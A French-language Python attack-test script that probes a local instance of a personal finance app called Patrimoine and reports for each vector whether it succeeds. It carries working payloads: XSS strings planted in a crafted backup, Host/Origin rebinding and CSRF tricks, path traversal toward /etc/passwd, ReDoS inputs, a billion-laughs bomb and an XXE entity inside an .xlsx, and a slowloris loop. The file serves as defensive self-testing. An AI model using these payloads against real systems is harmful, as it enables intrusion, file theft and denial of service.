"""Banc d'attaque n° 5 contre une instance LOCALE de Patrimoine (données jetables, aucun service tiers).

Vecteurs pas encore couverts par les bancs 1 à 4 : sauvegarde piégée (valeurs métier hors domaine), champs inconnus,
types inattendus, astuces d'en-têtes Host/Origin, traversée de /static, expressions régulières de l'import au
chronomètre, bombe XML dans un .xlsx, connexions laissées ouvertes (slowloris).
Chaque ligne affiche RÉUSSIE (la faille existe) ou échouée (l'application résiste), avec la preuve.
Usage : python banc5.py http://localhost:8540 [prep|attack]
"""
import base64
import io
import json
import os
import socket
import sys
import time
import zipfile

import commun
import httpx

BASE = sys.argv[1] if len(sys.argv) > 1 else f"http://localhost:{commun.PORT_BASE}"
MODE = sys.argv[2] if len(sys.argv) > 2 else "all"
PORT = int(BASE.rsplit(":", 1)[1])
PIN = "482915"
SP = str(commun.travail())
results = []


def report(code, name, succeeded, proof):
    results.append((code, name, succeeded, proof))
    print(f"{'RÉUSSIE ' if succeeded else 'échouée '} {code} {name}\n          preuve : {proof}", flush=True)


class Robust(httpx.Client):
    def request(self, *a, **k):
        try:
            return super().request(*a, **k)
        except (httpx.ReadError, httpx.RemoteProtocolError):
            return super().request(*a, **k)


http = Robust(base_url=BASE, timeout=60)


def auth(token):
    return {"Authorization": f"Bearer {token}"}


def unlock():
    r = http.post("/api/verrou/pin", json={"pin": PIN})
    return r.json().get("token") if r.status_code == 200 else None


def confirmed(call, token):
    r = call()
    if r.status_code == 403 and isinstance(r.json(), dict) and r.json().get("confirm"):
        http.post("/api/verrou/confirmer", json={"pin": PIN}, headers=auth(token))
        r = call()
    return r


state_path = os.path.join(SP, "banc5-etat.json")
if MODE in ("all", "prep"):
    setup = http.post("/api/verrou/creer", json={"pin": PIN, "confirmation": PIN}).json()
    TOKEN = setup["token"]
    json.dump({"recovery": setup["recovery_code"]}, open(state_path, "w"))
else:
    TOKEN = unlock()

# --------------------------------------------------------------------------- G1 sauvegarde piégée
INJECT = '"><a data-pwn="1" href="https://piege.example" style="position:fixed;inset:0;background:#c00">x</a><i x="'
HANDLER = '"><img data-pwn="2" src="x" onerror="window.__pwn=1"><i x="'
day = time.strftime("%Y-%m-%d")
month = day[:7]


def backup(tx_rows, accounts=None, extra_tables=None):
    tables = {"accounts": accounts or [{"id": 1, "name": "Compte test", "institution": "", "type": "courant",
                                       "balance_cents": 100000, "balance_date": day, "balance_known": 1,
                                       "created_at": day + "T00:00:00"}],
              "transactions": tx_rows}
    tables.update(extra_tables or {})
    return {"application": "patrimoine", "version": "x", "tables": tables}


def tx(i, **over):
    row = {"id": i, "account_id": 1, "date": day, "label": f"Opération {i}", "extra": "", "amount_cents": -1000 * i,
           "category": "courses", "category_source": "manuel", "bank_category": "", "note": "", "dedupe_key": f"k{i}",
           "import_id": None, "created_at": day + "T00:00:00"}
    row.update(over)
    return row


if MODE in ("all", "prep"):
    payload = backup([tx(1, category=INJECT), tx(2, category=HANDLER)],
                     extra_tables={"rules": [{"id": 1, "pattern": "SUPERMARCHE", "category": INJECT,
                                              "created_at": day + "T00:00:00"}],
                                   "budgets": [{"category": INJECT, "amount_cents": 5000}]})
    r = confirmed(lambda: http.post("/api/restore", json=payload, headers=auth(TOKEN)), TOKEN)
    sp = http.get(f"/api/spending?month={month}", headers=auth(TOKEN))
    cats = [c.get("category") for c in sp.json().get("categories", [])] if sp.status_code == 200 else []
    report("G1", "sauvegarde piégée : catégorie contenant du HTML acceptée puis renvoyée à l'interface",
           r.status_code == 200 and any("data-pwn" in str(c) for c in cats),
           f"restauration -> {r.status_code} ; catégories renvoyées par /api/spending : "
           f"{[str(c)[:40] for c in cats][:3]}")
    # G1b : règle piégée -> les prochaines opérations importées reçoivent la catégorie piégée
    csv = "Date;Libellé;Montant\n" + f"{day[8:10]}/{day[5:7]}/{day[:4]};CB SUPERMARCHE TEST;-12,30\n"
    pv = http.post("/api/import/preview", json={"filename": "r.csv", "content": base64.b64encode(csv.encode()).decode()},
                   headers=auth(TOKEN))
    got = [row.get("category") for row in (pv.json().get("sample") or pv.json().get("rows") or [])] \
        if pv.status_code == 200 else []
    report("G1b", "règle de catégorie piégée (venue d'une sauvegarde) appliquée aux nouveaux imports",
           any("data-pwn" in str(c) for c in got), f"aperçu d'import -> {pv.status_code} ; catégories : "
           f"{[str(c)[:30] for c in got][:2]}")

if MODE in ("all", "attack"):
    # G1c : date hors format -> pages en erreur (déni de service persistant jusqu'à réparation)
    bad = backup([tx(1, date="2026-1<b>")])
    r = confirmed(lambda: http.post("/api/restore", json=bad, headers=auth(TOKEN)), TOKEN)
    pages = {p: http.get(p, headers=auth(TOKEN)).status_code for p in
             ("/api/overview", "/api/spending", "/api/meta", "/api/transactions")}
    report("G1c", "sauvegarde avec une date hors format : pages de l'application en erreur",
           r.status_code == 200 and any(c >= 500 for c in pages.values()), f"restauration -> {r.status_code} ; {pages}")
    # G1d : type de compte et classe d'actif hors domaine
    odd = backup([tx(1)], accounts=[{"id": 1, "name": "C", "institution": "", "type": "<b>piege</b>",
                                     "balance_cents": 1, "balance_date": "pas une date", "balance_known": 1,
                                     "created_at": "x"}],
                 extra_tables={"holdings": [{"id": 1, "account_id": 1, "name": "H", "code": "", "asset_class": "<b>",
                                             "quantity": None, "unit_price": None, "pru": None, "value_cents": 10,
                                             "invested_cents": None, "fees_pct": 0, "updated_at": "x"}]})
    r = confirmed(lambda: http.post("/api/restore", json=odd, headers=auth(TOKEN)), TOKEN)
    pages = {p: http.get(p, headers=auth(TOKEN)).status_code for p in ("/api/overview", "/api/accounts", "/api/holdings")}
    report("G1d", "sauvegarde avec type de compte, classe d'actif et dates hors domaine acceptée",
           r.status_code == 200, f"restauration -> {r.status_code} ; pages : {pages}")
    # remise en état : données de démonstration
    confirmed(lambda: http.post("/api/demo", json={"confirm": "DEMO"}, headers=auth(TOKEN)), TOKEN)

    # ----------------------------------------------------------------------- G2 champs inconnus
    probes = {
        "POST /api/accounts (+id, +balance_cents)": http.post("/api/accounts", json={
            "name": "Champs", "type": "courant", "balance": 1, "id": 999, "balance_cents": 123456789}, headers=auth(TOKEN)),
        "PUT /api/verrou/reglages (+epoch)": http.put("/api/verrou/reglages", json={"idle_minutes": 5, "epoch": 0},
                                                     headers=auth(TOKEN)),
        "POST /api/verrou/pin (+admin)": http.post("/api/verrou/pin", json={"pin": PIN, "admin": True}),
        "POST /api/goals (+saved_cents)": http.post("/api/goals", json={"name": "O", "target": 10, "saved_cents": 10**9},
                                                    headers=auth(TOKEN)),
    }
    accepted = [k for k, v in probes.items() if v.status_code < 400]
    report("G2", "champs inconnus acceptés en silence au lieu d'être refusés (schémas non stricts)", bool(accepted),
           f"{len(accepted)}/{len(probes)} acceptés : {accepted}")

    # ----------------------------------------------------------------------- G3 types inattendus
    shapes = {"uid liste": [{"uid": ["x"]}], "uid absent": [{}], "nom objet": [{"uid": "x", "name": {"a": 1}}],
              "uid nombre": [{"uid": 5, "account_id": "new", "type": ["courant"]}]}
    codes = {k: http.post("/api/banques/comptes", json={"link_id": 1, "accounts": v}, headers=auth(TOKEN)).status_code
             for k, v in shapes.items()}
    report("G3", "types inattendus dans /api/banques/comptes : erreur 500 au lieu d'un refus propre",
           any(c >= 500 for c in codes.values()), str(codes))

    # ----------------------------------------------------------------------- G4 en-têtes Host / Origin
    hosts = {}
    for h in ("localhost.", "LOCALHOST:%d" % PORT, "127.0.0.1.:%d" % PORT, "localhost:%d@piege.example" % PORT,
              "piege.example#localhost", "[::1]:%d" % PORT, "0x7f.1:%d" % PORT, "localhost:%d.piege.example" % PORT):
        try:
            hosts[h] = http.get("/api/verrou", headers={"host": h}).status_code
        except httpx.HTTPError as exc:
            hosts[h] = exc.__class__.__name__
    origins = {}
    for o in ("http://localhost:%d.piege.example" % PORT, "http://localhost:%d@piege.example" % PORT, "null",
              "http://LOCALHOST:%d" % PORT, "http://localhost:%d/" % PORT, "https://localhost:%d" % PORT,
              "http://127.0.0.1:%d" % PORT, "http://localhost"):
        origins[o] = http.post("/api/verrou/verrouiller", json={}, headers={"origin": o} | auth("x")).status_code
    sfs = {s: http.post("/api/verrou/verrouiller", json={}, headers={"sec-fetch-site": s}).status_code
           for s in ("same-site", "cross-site", "none", "same-origin")}
    host_ok = [h for h, c in hosts.items() if c == 200 and h.lower().split(":")[0].rstrip(".") not in
               ("localhost", "127.0.0.1", "[", "[::1]")]
    # refus attendu : origines étrangères ; same-origin et none (adresse tapée) passent légitimement
    origin_ok = [o for o, c in origins.items() if c != 403 and ("piege" in o or o == "null")]
    report("G4", "astuces Host / Origin / Sec-Fetch-Site (rebinding, CSRF)", bool(host_ok or origin_ok),
           f"Host : {hosts} ; Origin : {origins} ; Sec-Fetch-Site : {sfs}")

    # ----------------------------------------------------------------------- G5 traversée de /static
    leaks = {}
    for p in ("/static/..%2f..%2f..%2fpyproject.toml", "/static/%2e%2e/%2e%2e/api.py", "/static/..\\..\\api.py",
              "/static/....//....//api.py", "/static/%252e%252e/api.py", "/static/app.js%00.png",
              "/static//etc/passwd", "/static/../../../../etc/passwd", "/static/.%2e/.%2e/api.py"):
        try:
            r = http.get(p)
            if r.status_code == 200 and (b"import" in r.content[:2000] or b"root:" in r.content[:2000]
                                         or b"[project]" in r.content[:2000]):
                leaks[p] = r.status_code
        except httpx.HTTPError:
            pass
    report("G5", "traversée de répertoire par /static (9 variantes)", bool(leaks), str(leaks) or "aucune fuite")

    # ----------------------------------------------------------------------- G6 expressions régulières au chronomètre
    def preview(name, data):
        t0 = time.perf_counter()
        r = http.post("/api/import/preview", json={"filename": name, "content": base64.b64encode(data).decode()},
                      headers=auth(TOKEN))
        return r.status_code, time.perf_counter() - t0

    samples = {
        "OFX LEDGERBAL non fermés": b"OFXHEADER:100\n<OFX>" + b"<LEDGERBAL>" * 60000 + b"<BALAMT>1",
        "OFX STMTTRN vides": b"OFXHEADER:100\n<OFX>" + b"<STMTTRN><DTPOSTED>2024" * 30000,
        "CSV dates presque valides": ("Date;Libellé;Montant\n" + "1/1/1 1:11" + "1" * 990 + ";x;1\n").encode() * 300,
        "CSV montants 39 car.": ("Date;Libellé;Montant\n" + ("01/01/2024;x;" + "1 " * 19 + "x\n") * 20000).encode(),
        "CSV préambule solde": (("Solde " + "1 000 " * 150 + "\n") * 40 + "Date;Libellé;Montant\n01/01/2024;x;1\n").encode(),
    }
    times = {k: preview(k + ".csv", v) for k, v in samples.items()}
    slow = {k: v for k, v in times.items() if v[1] > 5}
    report("G6", "expressions régulières de l'import : temps de calcul explosif (ReDoS)", bool(slow),
           "; ".join(f"{k} : {c} en {t:.2f} s" for k, (c, t) in times.items()))

    # ----------------------------------------------------------------------- G7 bombe XML dans un .xlsx
    def xlsx(shared):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/><Override PartName="/xl/sharedStrings.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sharedStrings+xml"/></Types>')
            z.writestr("_rels/.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>')
            z.writestr("xl/workbook.xml", '<?xml version="1.0"?><workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets></workbook>')
            z.writestr("xl/_rels/workbook.xml.rels", '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/></Relationships>')
            z.writestr("xl/sharedStrings.xml", shared)
            z.writestr("xl/worksheets/sheet1.xml", '<?xml version="1.0"?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row></sheetData></worksheet>')
        return buf.getvalue()

    lol = ('<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol">'
           + "".join(f'<!ENTITY lol{i} "{("&lol%s;" % (i - 1 if i > 1 else "")) * 10}">' for i in range(1, 10))
           + ']><sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>&lol9;</t></si></sst>')
    xxe = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]>'
           '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>&e;</t></si></sst>')
    bomb = preview("bombe.xlsx", xlsx(lol))
    leak = http.post("/api/import/preview", json={"filename": "xxe.xlsx", "content": base64.b64encode(xlsx(xxe)).decode()},
                     headers=auth(TOKEN))
    report("G7", "bombe XML (milliard de « lol ») et entité externe (XXE) dans un .xlsx",
           bomb[1] > 10 or b"root:" in leak.content,
           f"bombe -> {bomb[0]} en {bomb[1]:.2f} s ; XXE -> {leak.status_code} {leak.text[:90]!r}")

    # ----------------------------------------------------------------------- G8 connexions laissées ouvertes
    held, opened = [], 0
    for i in range(int(os.environ.get("SLOW_CONNS", "300"))):
        try:
            s = socket.create_connection(("127.0.0.1", PORT), timeout=3)
            s.sendall(b"GET /api/health HTTP/1.1\r\nHost: localhost\r\n")      # en-têtes jamais terminés
            held.append(s)
            opened += 1
        except OSError:
            break
    time.sleep(float(os.environ.get("SLOW_WAIT", "75")))
    alive = 0
    for s in held:
        try:
            s.settimeout(0.05)
            data = s.recv(1)
            alive += 0 if data == b"" else 1
        except socket.timeout:
            alive += 1
        except OSError:
            pass
    try:
        hc = httpx.get(BASE + "/api/health", timeout=5).status_code
    except httpx.HTTPError as exc:
        hc = exc.__class__.__name__
    for s in held:
        s.close()
    report("G8", "connexions aux en-têtes jamais terminés gardées sans limite de temps (épuisement des descripteurs)",
           alive > opened // 2 or hc != 200,
           f"{opened} connexions ouvertes, {alive} encore tenues après {os.environ.get('SLOW_WAIT', '75')} s ; "
           f"requête légitime pendant l'attaque -> {hc}")

    print("\n== bilan :", sum(1 for r in results if r[2]), "attaque(s) réussie(s) sur", len(results))
